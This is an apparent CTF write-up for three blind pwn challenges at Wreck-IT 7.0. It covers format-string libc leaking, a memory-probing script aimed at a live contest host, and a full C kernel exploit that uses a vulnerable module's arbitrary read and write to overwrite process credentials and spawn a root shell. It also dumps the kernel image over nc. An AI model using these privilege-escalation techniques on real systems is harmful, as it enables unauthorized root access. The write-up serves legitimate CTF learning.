---
title: 3x Blind Pwn Challenges in a Single CTF - Wreck-IT 7.0
description: Writeup for the 7th installment of Wreck-IT with 3x blind challenges
publishedAt: 2026-07-19
tags:
  - CTF
  - pwn
  - binary exploitation
  - blind
draft: false
featured: true
---

**This post is a heavily WIP**

Yesterday, I participated in a local CTF named Wreck-IT organized by the National Cyber and Crypto Polytechnic. During the competition I solved 2/3 of the Pwn challenges that were all blind.

![blind](./wreckit.png)

I have covered a similar challenge in (this post)[BUCKEYE POST LINK] if you want to take a look.

## Blind Girl

As with all the pwn challenges in this CTF, we were only given the remote interaction and no attachments whatsoever (not even a challenge description).

![interaction](./initial-interact.png)

As you can see, my pwn instincts immediately tried doing format string payloads with `%p` and it worked. My initial assumption after realizing this is "oh okay we just leak libc, find the exact libc version using a libc database and just do the classic %n payloads to write a ROP chain on the stack".
Well, it turns out i was dead wrong.

![realization](./found-bss.png)
The buffer is actually stored in the BSS section as seen by the addresses starting with `0x55` instead of `0x7ff`. This means that we can't do normal format string write exploits, we need to get a little creative.

### Leaking LIBC - The easy part

Okay first and foremost, let's just try to find the LIBC version. We need a LIBC pointer for that. Thankfully theres this one at offset 9.

![libc-off](./libc.png)

From the looks of it and the fact that it's located very near the top of the stack, I deduced that this might be a `__libc_start_main+0x???` address. Of course, I don't know the exact offset and I decided to do something that was **a little bit overkill**.

With the stuff we have now, we can actually have a read primitive but with only the pointers that are available on the stack. So what I did is to use the known machine code of that `__libc_start_main` symbol aswell as the 3 least significant nibbles to search for a match.

In a VPS, I cloned [the libc database repo](https://github.com/niklasb/libc-database) and calmly waited until it builds the 800MB+ database. Then, I wrote this script to find the exact LIBC version:

```py
from pathlib import Path

signature = bytes.fromhex("89 c7 e8 2f 74 01")

for path in sorted(Path("libc-database").rglob("*.so")):
    data = path.read_bytes()
    offset = data.find(signature)

    while offset != -1:
        if offset & 0xFFF == 0x24A:
            print(f"{path}: {offset:#x}")
            offset = data.find(signature, offset + 1)
```

![found libc](./found-libc.png)

Cool, now we can easily find the LIBC base like this:

```py
libc_leak = int(query(b"%9$p"), 16)
libc.address = libc_leak - 0x2724A
```

### Arbitrary Write - The hard part

The key observation are these pointers here:

![arb write 1](./arbwrite1.png)

We need to write multiple times, using %ln simply doesn't cut it as that requires writing an impractically huge number of characters. Using `%hn` reduces each write to a short value, and four writes can reconstruct a complete 64-bit word.

## Blind Saint

...

I began with a simple memory sweep to see what we're dealing with.

```py
for idx in range(-500, 500):
    print(idx, hex(read_index(idx)))
```

![saint leaks](./saint-leaks.png)

Okay from here we see LIBC, PIE pointers, and no stack pointers. So we know for sure the origin is located in BSS section.

### Finding PIE base

For this I wrote a script to find the safe read boundary using binary search. I did this to find the lowest mapped index to find PIE base.

```py
from pwn import *

HOST, PORT = "35.198.248.110", 25707


def try_read(io, idx):
    try:
        io.sendlineafter(b">>> ", f"read {idx}".encode())
        line = io.recvline(timeout=2).strip()
        if not line:
            return None, True
        val = int(line, 16) if line.startswith(b"0x") else int(line)
        return val, False
    except (EOFError, PwnlibException):
        return None, True


def find_boundary(direction):
    io = remote(HOST, PORT, level="error")
    lo, hi, step, idx = 0, None, 64, 0
    while True:
        idx += direction * step
        val, crashed = try_read(io, idx)
        if crashed:
            hi = idx
            break
        lo = idx
        step *= 2
    io.close()

    while abs(hi - lo) > 1:
        mid = (lo + hi) // 2
        io = remote(HOST, PORT, level="error")
        val, crashed = try_read(io, mid)
        io.close()
        if crashed:
            hi = mid
        else:
            lo = mid
    return lo


neg_bound = find_boundary(-1)
pos_bound = find_boundary(+1)
print(neg_bound, pos_bound)
```

![saint fuzz](./saint-fuzz.png)

## Blind Goddess (Upsolve)

I didn't manage to solve this in during the competition but in my opinion, this one is unexpectedly the easiest out of the three.

It's a blind kernel challenge in the sense that we didn't get the kernel image. But other than that we do have access to the vulnerable kernel module and can download it from the instance.
![goddess 1](./goddess-1.png)

The file was pretty small so I did the easy way and just converted the file to base64.

```
~ $ cat vuln.ko | base64
f0VMRgIBAQAAAAAAAAAAAAEAPgABAAAAAAAAAAAAAAAAAAAAAAAAAPAaAAAAAAAAAAAAAEAAAAAA
AEAAJQAkAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAACQkJCQkJCQkJCQ
kJCQkJCQ8w8e+jHA6QAAAAAPH0QAAJCQkJCQkJCQkJCQkJCQkJDzDx76U4nzSIPsIGVIizUAAAAA
SIl0JBhIidZIiee6GAAAAEjHBCQAAAAASMdEJAgAAAAASMdEJBAAAAAA6AAAAABIhcB1dUiLVCQQ
SI1C/0g9/w8AAHdtgfsBVhjAdEJIx8Dn////gfsCVhjAdBlIi1QkGGVIKxUAAAAAdVBIg8QgW+kA
AAAASIt0JAhIizwk6AAAAABI99hIGcBIg+Dy681IizQkSIt8JAjoAAAAAEj32EgZwEiD4PLrs0jH
[...]
```

Upon opening the module in a decompiler, we can see that we have very strong exploit primitives.

```c

__int64 __fastcall vuln_ioctl(__int64 a1, int a2, __int64 a3)
{
  __int64 result; // rax
  __int64 v4; // [rsp+0h] [rbp-28h] BYREF
  __int64 v5; // [rsp+8h] [rbp-20h]
  __int64 v6; // [rsp+10h] [rbp-18h]
  unsigned __int64 v7; // [rsp+18h] [rbp-10h]

  v7 = __readgsqword((unsigned int)&_ref_stack_chk_guard);
  v4 = 0;
  v5 = 0;
  v6 = 0;
  if ( copy_from_user(&v4, a3, 24) )
    return -14;
  if ( (unsigned __int64)(v6 - 1) > 0xFFF )
    return -22;
  if ( a2 == 0xC0185601 )
    return -(__int64)(copy_to_user(v5, v4) != 0) & 0xFFFFFFFFFFFFFFF2LL;
  result = -25;
  if ( a2 == 0xC0185602 )
    return -(__int64)(copy_from_user(v4, v5, v6) != 0) & 0xFFFFFFFFFFFFFFF2LL;
  return result;
}

```

This is arbitrary read from the kernel,

```c
  if ( a2 == 0xC0185601 )
    return -(__int64)(copy_to_user(v5, v4) != 0) & 0xFFFFFFFFFFFFFFF2LL;

```

And this is arbitrary write,

```c
  if ( a2 == 0xC0185602 )
    return -(__int64)(copy_from_user(v4, v5, v6) != 0) & 0xFFFFFFFFFFFFFFF2LL;

```

So we essentially have the same primitives as the second challenge, only this time our playground is the Linux kernel itself.

### Exfiltrating The Kernel Image

I wrote a program that finds the kernel base and from there on dumps it into a file with the arbitrary read. The KASLR slide (or entropy) is actually only 9 bits which makes it easy to brute force.

```c

#include <fcntl.h>
#include <kpwn/kpwn.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/types.h>
#include <unistd.h>

#define NOKASLR 0xffffffff81000000
#define SPRAY 100
int fd;
int spray[SPRAY];
unsigned long kbase;
unsigned long commit_creds;
unsigned long prepare_kernel_cred;

void shell() { system("/bin/sh"); }
// DEFINE_RET2USR(r2u, state, prepare_kernel_cred, commit_creds, win);
//
//
#define AAR 0xC0185601
#define AAW 0xC0185602
#define CHUNK 4096
#define MAX_DUMP (512ULL << 20)
#define STOP_HOLE (32ULL << 20)
unsigned char buf[CHUNK];
struct request {
  uint64_t src;
  uint64_t dest;
  uint64_t size;
};
int main() {
  fd = open("/dev/vuln", O_RDONLY);
  if (fd < 0)
    return 1;

  struct request req = {
      .dest = (uint64_t)buf,
      .size = CHUNK,
  };

  for (kbase = NOKASLR; kbase < 0xffffffffc0000000; kbase += 0x200000) {
    req.src = kbase;
    if (ioctl(fd, AAR, &req) == 0)
      break;
  }

  if (kbase >= 0xffffffffc0000000)
    return 1;

  log_success("kbase: %lx\n", kbase);

  FILE *f = fopen("vmlinux", "wb+");
  if (!f)
    return 1;

  uint64_t limit = 0xffffffffc0000000ULL - kbase;
  uint64_t last_good = 0;
  uint64_t holes = 0;

  if (limit > MAX_DUMP)
    limit = MAX_DUMP;

  for (uint64_t i = 0; i < limit; i += CHUNK) {
    req.src = kbase + i;

    if (ioctl(fd, AAR, &req) == 0) {
      if (fseeko(f, (off_t)i, SEEK_SET) != 0 ||
          fwrite(buf, 1, CHUNK, f) != CHUNK) {
        fclose(f);
        return 1;
      }
      last_good = i + CHUNK;
      holes = 0;
    } else if (last_good && (holes += CHUNK) >= STOP_HOLE) {
      break;
    }
  }

  if (!last_good || fflush(f) != 0 ||
      ftruncate(fileno(f), (off_t)last_good) != 0) {
    fclose(f);
    return 1;
  }

  fclose(f);
  close(fd);
}

```

I downloaded it from the instance using `nc` by running `nc <host> <port> vmlinux`, while listening on my local machine and exposing the listener through a [Pinggy](https://pinggy.io/) tunnel.

Next I used the `vmlinux-to-elf` tool to extract the kernel symbols. There was some problems with the current version of the tool when dealing with newer Linux versions because of the relative addressing.

I asked Codex to make a patch and this is what it come up with https://github.com/adamrayyana/vmlinux-to-elf.

### Getting Root

Usually in kernel challenges where we have arbitrary write, we could do something like [overwriting `modprobe_path`/`core_pattern`](https://blog.zafirr.dev/id/2026-04-10-modprobe_path-and-core_pattern)
It won't work in this challenge because the challenge author said that it was disabled. So I decided to do the cred overwrite method.

In the Linux kernel, a process's credentials, including its UID, are referenced from its `struct task_struct`. To locate the current process, we first set its `comm` field to something unique so we can distinguish it. Then starting from `init_task`, we iterate over the task list until we find the `task_struct` whose `comm` matches our chosen name. Once we found the exact process, we simply overwrite its `uid` field to 0. This method requires finding some several offsets in the `task_struct` like the linked list, `comm`, etc. It's explained really well in [this write-up](https://nordrljos.dev/CTFs/2025/techomfest-quals.html#ezpu) if you want a more in-depth explanation.

### Solver

:::spoiler[exploit.c]

```c
#include <fcntl.h>
#include <kpwn/kpwn.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <unistd.h>

#define NOKASLR 0xffffffff81000000
#define AAR 0xC0185601
#define AAW 0xC0185602
#define INIT_TASK 0x1e0ea00
#define TASK_LIST_OFF 0x4e8
#define REAL_CRED_OFF 0x780
#define CRED_OFF 0x788
#define COMM_OFF 0x798

static int fd;
static uint64_t kbase;

struct request {
  uint64_t src;
  uint64_t dest;
  uint64_t size;
};

static int xfer(unsigned long cmd, uint64_t addr, const void *data,
                uint64_t size) {
  struct request req = {
      .src = addr,
      .dest = (uint64_t)data,
      .size = size,
  };
  return ioctl(fd, cmd, &req);
}

static int aar(uint64_t addr, void *data, uint64_t size) {
  return xfer(AAR, addr, data, size);
}

static int aaw(uint64_t addr, const void *data, uint64_t size) {
  return xfer(AAW, addr, data, size);
}

static uint64_t read64(uint64_t addr) {
  uint64_t value;
  if (aar(addr, &value, sizeof(value)) != 0)
    return 0;
  return value;
}

static uint64_t find_kbase(void) {
  uint8_t byte;

  for (uint64_t base = NOKASLR; base < 0xffffffffc0000000; base += 0x200000) {
    if (aar(base, &byte, sizeof(byte)) == 0)
      return base;
  }

  return 0;
}

void win() { system("/bin/sh"); }

int main(void) {
  static const char target[] = "ADAMRAYY";
  char comm[17];
  uint64_t init_task, init_cred, current = 0;

  if (prctl(PR_SET_NAME, target, 0, 0, 0) != 0)
    return 1;

  fd = open("/dev/vuln", O_RDONLY);
  if (fd < 0)
    return 1;

  kbase = find_kbase();
  if (!kbase)
    return 1;

  init_task = kbase + INIT_TASK;
  init_cred = read64(init_task + CRED_OFF);
  current = read64(init_task + TASK_LIST_OFF) - TASK_LIST_OFF;

  for (unsigned int i = 0; i < 4096 && current != init_task; i++) {
    memset(comm, 0, sizeof(comm));
    if (aar(current + COMM_OFF, comm, 16) != 0)
      return 1;

    if (strcmp(comm, target) == 0)
      break;

    current = read64(current + TASK_LIST_OFF) - TASK_LIST_OFF;
  }

  if (!init_cred || current == init_task || strcmp(comm, target) != 0)
    return 1;

  if (aaw(current + REAL_CRED_OFF, &init_cred, sizeof(init_cred)) != 0 ||
      aaw(current + CRED_OFF, &init_cred, sizeof(init_cred)) != 0)
    return 1;

  log_success("kbase: %lx task: %lx uid: %u\n", kbase, current, getuid());
  win();
  return 1;
}

```

:::
